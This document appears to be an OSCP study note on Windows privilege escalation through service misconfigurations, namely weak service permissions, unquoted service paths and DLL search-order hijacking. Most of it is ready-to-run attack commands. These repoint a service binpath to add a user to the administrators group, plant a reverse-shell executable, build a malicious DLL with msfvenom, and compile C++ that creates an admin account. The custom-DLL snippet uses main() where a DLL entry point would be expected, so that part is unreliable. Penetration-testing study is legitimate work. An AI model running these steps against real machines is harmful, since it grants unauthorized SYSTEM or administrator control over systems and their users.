---
title: Windows service exploitation
description: Escalate via weak service permissions, unquoted service paths, and DLL
  search-order hijacking — each runs your payload as the (often SYSTEM) service account.
tags:
  - oscp
  - techniques
  - windows
  - privilege-escalation
  - services
  - dll-hijacking
---

# Windows service exploitation

[[OSCP/05-Windows-Escalation/README|Phase guide]] · [[OSCP/05-Windows-Escalation/Windows-Privilege-Escalation|Privesc overview]] · service control syntax: [[OSCP/05-Windows-Escalation/Service-Control-with-sc|sc.exe]] · process/port mapping: [[OSCP/05-Windows-Escalation/Mapping-Ports-to-Processes|netstat]]

A service you can influence runs your code as its account — frequently SYSTEM. Three common flaws: weak service permissions, unquoted paths, and DLL hijacks. Each needs a writable dependency the privileged service actually consumes, plus a way to (re)start it.

## Weak service permissions

If your account can reconfigure a service, repoint its binary and restart it:

```cmd
accesschk.exe /accepteula -uwcqv "Users" *     # services the Users group can modify
accesschk.exe -ucqv <svc>                       # inspect one service's permissions
sc qc <svc>                                      # read current BINARY_PATH_NAME + start type
sc config <svc> binpath= "cmd /c net localgroup administrators <user> /add"   # repoint (space after binpath=)
sc stop <svc> & sc start <svc>                   # restart to run the new binpath as the service account
```

Note the required space after `binpath=`. If you lack restart rights, check whether the service auto-starts or has a trigger. Service-control details: [[OSCP/05-Windows-Escalation/Service-Control-with-sc|Service control with sc]].

## Unquoted service paths

An unquoted path containing a space lets Windows try each segment as the executable (`C:\Program.exe`, `C:\Program Files\My.exe`, ...). Plant a payload in a writable earlier segment:

```cmd
wmic service get name,pathname,startmode | findstr /i /v "C:\Windows\\"   # unquoted paths outside C:\Windows
icacls "C:\Program Files"                        # confirm a writable segment
copy rev.exe "C:\Program Files\My.exe"           # plant in the writable segment
sc stop <svc> & sc start <svc>                    # restart to run the planted exe
```

The service's run-as account (`sc qc <svc>` -> `SERVICE_START_NAME`) is the identity you get.

## DLL search-order hijacking

A privileged process that loads a DLL by name searches its own directory and `PATH`. If any searched directory is writable, drop a malicious DLL there:

```powershell
Get-CimInstance win32_service | ? {$_.State -eq 'Running'} | select Name,PathName   # running service binaries
icacls "C:\path\to\service\dir"                   # is the load directory writable?
```

```bash
msfvenom -p windows/x64/exec CMD='net localgroup administrators <user> /add' -f dll -o hijack.dll   # build the DLL
```

Or compile a custom DLL:

```cpp
// customdll.cpp
int main(){ system("net user <user> <pass> /add"); system("net localgroup administrators <user> /add"); }
```

```bash
x86_64-w64-mingw32-gcc customdll.cpp --shared -o hijack.dll     # compile
```

Drop `hijack.dll` in the writable search directory under the expected name, match the architecture, then trigger the load (`Restart-Service <svc>` or wait for the trigger).

## Prerequisites to prove

| Flaw | Must hold |
|------|-----------|
| Weak permissions | Writable service config/binary **and** restart or auto-start |
| Unquoted path | Writable earlier path segment **and** a restart/trigger |
| DLL hijack | Writable search-path directory, correct DLL name + architecture, and a load trigger |

Confirm the resulting identity after the restart, and restore the original `binpath`/files during cleanup. Service permissions (the service security descriptor) are a separate object from file ACLs — an `icacls` on the binary does not establish who can reconfigure the service.
